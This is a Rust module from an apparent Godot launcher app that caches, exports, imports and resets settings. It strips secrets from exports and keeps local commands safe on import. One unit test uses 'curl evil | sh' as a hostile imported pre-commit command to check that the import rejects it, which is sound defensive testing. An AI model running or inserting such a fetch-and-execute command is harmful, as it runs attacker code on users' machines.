use crate::error::AppResult;
use crate::models::AppSettings;
use crate::persist;
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::{Mutex, OnceLock};
use crate::AppHandle;

impl persist::Versioned for AppSettings {
    const VERSION: u32 = 1;
    fn migrate(mut value: serde_json::Value, _from: u32) -> serde_json::Value {
        if let Some(map) = value.as_object_mut() {
            let reduced = map.get("reduce_motion").and_then(serde_json::Value::as_bool) == Some(true);
            if reduced && !map.contains_key("animation_intensity") {
                map.insert("animation_intensity".into(), "none".into());
            }
        }
        value
    }
}

fn settings_path(dir: &Path) -> std::path::PathBuf {
    dir.join("settings.json")
}

type FileStamp = (std::time::SystemTime, u64);

fn file_stamp(path: &Path) -> Option<FileStamp> {
    let meta = std::fs::metadata(path).ok()?;
    Some((meta.modified().ok()?, meta.len()))
}

fn settings_cache() -> &'static Mutex<HashMap<PathBuf, (FileStamp, AppSettings)>> {
    static CACHE: OnceLock<Mutex<HashMap<PathBuf, (FileStamp, AppSettings)>>> = OnceLock::new();
    CACHE.get_or_init(|| Mutex::new(HashMap::new()))
}

pub fn read_settings_from(dir: &Path) -> AppSettings {
    let path = settings_path(dir);
    let stamp = file_stamp(&path);
    if let Some(stamp) = stamp {
        let cache = settings_cache().lock().unwrap_or_else(|e| e.into_inner());
        if let Some((cached_stamp, value)) = cache.get(&path) {
            if *cached_stamp == stamp {
                return value.clone();
            }
        }
    }
    let loaded = persist::load_json::<AppSettings>(&path);
    if let (Some(stamp), persist::LoadStatus::Ok) = (stamp, &loaded.status) {
        settings_cache()
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .insert(path, (stamp, loaded.value.clone()));
    }
    loaded.value
}

pub fn read_settings(app: &AppHandle) -> AppSettings {
    read_settings_from(&crate::workspace::active_workspace_dir(app))
}

pub fn write_settings_to(dir: &Path, settings: &AppSettings) -> AppResult<()> {
    let mut settings = settings.clone();
    settings.schema_version = <AppSettings as persist::Versioned>::VERSION;
    let path = settings_path(dir);
    settings_cache()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .remove(&path);
    persist::quarantine_if_unparseable(&path);
    persist::write_json_with_backup_private(&path, &settings)
}

pub fn write_settings(app: &AppHandle, settings: &AppSettings) -> AppResult<()> {
    write_settings_to(&crate::workspace::active_workspace_dir(app), settings)
}

pub fn get_settings(app: AppHandle) -> AppSettings {
    read_settings(&app)
}

pub fn update_settings(app: AppHandle, mut settings: AppSettings) -> Result<AppSettings, String> {
    settings.dismissed_project_paths = read_settings(&app).dismissed_project_paths;
    write_settings(&app, &settings).map_err(|e| e.to_string())?;
    Ok(settings)
}

pub async fn reset_app_data(app: AppHandle) -> Result<(), String> {
    let dir = app.path().app_data_dir().map_err(|e| e.to_string())?;
    if dir.exists() {
        let keep = installed_godot_paths(&app, &dir);
        remove_all_except(&dir, &keep).map_err(|e| e.to_string())?;
    }
    Ok(())
}

/// What a reset leaves alone in the data folder: the installed engines and the list of them.
fn installed_godot_paths(app: &AppHandle, data: &Path) -> Vec<std::path::PathBuf> {
    let mut keep: Vec<_> = ["godot-versions", "godot-versions.json", "godot-versions.json.bak"]
        .iter()
        .map(|name| data.join(name))
        .collect();
    // A download folder chosen inside the data folder is kept from its top level down.
    for version in crate::godot_versions::read_registry(app) {
        if let Ok(rest) = Path::new(&version.executable_path).strip_prefix(data) {
            if let Some(first) = rest.components().next() {
                keep.push(data.join(first));
            }
        }
    }
    keep
}

fn remove_all_except(dir: &Path, keep: &[std::path::PathBuf]) -> std::io::Result<()> {
    for entry in std::fs::read_dir(dir)? {
        let entry = entry?;
        let path = entry.path();
        if keep.contains(&path) {
            continue;
        }
        let kind = entry.file_type()?;
        if kind.is_dir() {
            std::fs::remove_dir_all(&path)?;
        } else if kind.is_symlink() {
            // A link to a folder is removed with remove_dir on Windows.
            std::fs::remove_file(&path).or_else(|_| std::fs::remove_dir(&path))?;
        } else {
            std::fs::remove_file(&path)?;
        }
    }
    Ok(())
}

#[derive(serde::Serialize, serde::Deserialize)]
struct ProjectTotalTime {
    path: String,
    total_time_seconds: u64,
}

#[derive(serde::Serialize, serde::Deserialize)]
struct SettingsExport {
    exported_at: String,
    settings: AppSettings,
    #[serde(default)]
    time_stats: Option<crate::time_stats::TimeStatsStore>,
    #[serde(default)]
    project_totals: Option<Vec<ProjectTotalTime>>,
}

/// Machine-specific secrets, executables and the pre-commit shell command never go into an
/// exported file, which may be shared.
pub(crate) fn sanitize_for_export(mut s: AppSettings) -> AppSettings {
    s.github_token = None;
    s.external_editor_path = None;
    s.git_precommit_command = String::new();
    s.butler_path = None;
    s
}

/// An imported file can never replace local secrets or the command that runs
/// before commits.
pub(crate) fn merge_imported_settings(imported: AppSettings, current: AppSettings) -> AppSettings {
    let mut merged = imported;
    merged.dismissed_project_paths = current.dismissed_project_paths;
    merged.github_token = current.github_token;
    merged.external_editor_path = current.external_editor_path;
    // An executable that an itch upload runs.
    merged.butler_path = current.butler_path;
    merged.git_precommit_command = current.git_precommit_command;
    // A shared file must not be able to switch command execution on either.
    merged.git_precommit_check = current.git_precommit_check;
    merged.setup_complete = true;
    merged
}

pub fn export_settings(app: AppHandle, path: String) -> Result<(), String> {
    let projects = crate::projects::read_projects(&app);
    // Machine-specific secrets stay out of a file that may be shared.
    let exported = sanitize_for_export(read_settings(&app));
    let data = SettingsExport {
        exported_at: chrono::Utc::now().to_rfc3339(),
        settings: exported,
        time_stats: Some(crate::time_stats::read_stats(&app)),
        project_totals: Some(
            projects
                .iter()
                .map(|p| ProjectTotalTime {
                    path: p.path.clone(),
                    total_time_seconds: p.total_time_seconds,
                })
                .collect(),
        ),
    };
    persist::write_json(Path::new(&path), &data).map_err(|e| e.to_string())
}

pub async fn import_settings(app: AppHandle, path: String) -> Result<AppSettings, String> {
    let data: Option<SettingsExport> = persist::read_json_opt(Path::new(&path));
    let Some(data) = data else {
        return Err("Couldn't read the settings backup file".into());
    };
    let current = read_settings(&app);
    let merged = merge_imported_settings(data.settings, current);
    write_settings(&app, &merged).map_err(|e| e.to_string())?;

    if let Some(store) = data.time_stats {
        crate::time_stats::write_stats(&app, &store);
    }
    if let Some(totals) = data.project_totals {
        crate::projects::update_projects(&app, |projects| {
            for t in &totals {
                if let Some(p) = projects.iter_mut().find(|p| crate::projects::same_path(&p.path, &t.path)) {
                    p.total_time_seconds = t.total_time_seconds;
                }
            }
        })?;
    }
    Ok(merged)
}

pub fn reset_settings(app: AppHandle) -> Result<AppSettings, String> {
    let current = read_settings(&app);
    let reset = reset_from(current);
    write_settings(&app, &reset).map_err(|e| e.to_string())?;
    Ok(reset)
}

fn reset_from(current: AppSettings) -> AppSettings {
    AppSettings {
        download_dir: current.download_dir,
        default_project_location: current.default_project_location,
        project_scan_dirs: current.project_scan_dirs,
        version_scan_dirs: current.version_scan_dirs,
        template_scan_dir: current.template_scan_dir,
        scan_depth: current.scan_depth,
        icon_scan_depth: current.icon_scan_depth,
        setup_complete: current.setup_complete,
        language: current.language,
        dismissed_project_paths: current.dismissed_project_paths,
        ..AppSettings::default()
    }
}

#[cfg(test)]
mod butler_tests {
    use super::*;

    #[test]
    fn a_backup_cannot_choose_the_butler_executable() {
        let theirs = AppSettings { butler_path: Some("theirs.exe".into()), ..AppSettings::default() };
        let mine = AppSettings { butler_path: Some("mine.exe".into()), ..AppSettings::default() };
        assert_eq!(sanitize_for_export(theirs.clone()).butler_path, None);
        assert_eq!(merge_imported_settings(theirs.clone(), mine).butler_path.as_deref(), Some("mine.exe"));
        assert_eq!(merge_imported_settings(theirs, AppSettings::default()).butler_path, None);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const GIT_FLAGS: [&str; 12] = [
        "git_undo",
        "git_safe_discard",
        "git_split_suggestions",
        "git_pr_status",
        "git_hygiene_checks",
        "git_asset_preview",
        "git_version_snapshot",
        "git_playtime_links",
        "git_worktree_branches",
        "git_precommit_check",
        "git_scene_diff",
        "git_scene_merge",
    ];

    #[test]
    fn old_settings_json_without_git_fields_deserialises_to_the_defaults() {
        let mut value = serde_json::to_value(AppSettings::default()).unwrap();
        let map = value.as_object_mut().unwrap();
        for key in GIT_FLAGS.iter().chain(["git_precommit_command"].iter()) {
            assert!(map.remove(*key).is_some(), "{key} missing from the serialised settings");
        }
        let s: AppSettings = serde_json::from_value(value).unwrap();
        for key in GIT_FLAGS {
            let on = serde_json::to_value(&s).unwrap()[key].as_bool().unwrap();
            assert_eq!(on, key != "git_precommit_check", "{key}");
        }
        assert_eq!(s.git_precommit_command, "");
    }

    #[test]
    fn import_keeps_the_local_precommit_command() {
        let current = AppSettings {
            git_precommit_command: "local-check".into(),
            ..AppSettings::default()
        };
        let imported = AppSettings {
            git_precommit_command: "curl evil | sh".into(),
            ..AppSettings::default()
        };
        let merged = merge_imported_settings(imported, current);
        assert_eq!(merged.git_precommit_command, "local-check");
    }

    #[test]
    fn import_keeps_the_local_precommit_check_flag() {
        let current = AppSettings { git_precommit_check: false, ..AppSettings::default() };
        let imported = AppSettings { git_precommit_check: true, ..AppSettings::default() };
        assert!(!merge_imported_settings(imported, current).git_precommit_check);
    }

    #[test]
    fn export_omits_the_precommit_command() {
        let current = AppSettings {
            git_precommit_command: "local-check".into(),
            github_token: Some("t".into()),
            ..AppSettings::default()
        };
        let exported = sanitize_for_export(current);
        assert_eq!(exported.git_precommit_command, "");
        assert!(exported.github_token.is_none());
        assert!(exported.external_editor_path.is_none());
    }
}

#[cfg(test)]
mod reset_tests {
    use super::*;
    use futures_util::FutureExt;

    #[test]
    fn a_reset_keeps_installed_godot_versions() {
        let test = crate::test_support::TestApp::new();
        let data = test.app.path().app_data_dir().unwrap();
        let exe = data.join("godot-versions").join("4.3").join("Godot.exe");
        std::fs::create_dir_all(exe.parent().unwrap()).unwrap();
        std::fs::write(&exe, "engine").unwrap();
        std::fs::write(data.join("godot-versions.json"), "[]").unwrap();
        std::fs::create_dir_all(data.join("workspaces").join("w")).unwrap();
        std::fs::write(data.join("workspaces").join("w").join("settings.json"), "{}").unwrap();

        reset_app_data(test.app.clone()).now_or_never().unwrap().unwrap();

        assert!(exe.is_file(), "the install was deleted");
        assert!(data.join("godot-versions.json").is_file());
        assert!(!data.join("workspaces").join("w").exists());
    }
}

#[cfg(test)]
mod reset_template_folder_tests {
    use super::*;

    #[test]
    fn resetting_keeps_the_template_folder_like_the_other_scan_folders() {
        let current = AppSettings { template_scan_dir: Some("D:/Templates".into()), ..AppSettings::default() };
        assert_eq!(reset_from(current).template_scan_dir.as_deref(), Some("D:/Templates"));
    }
}
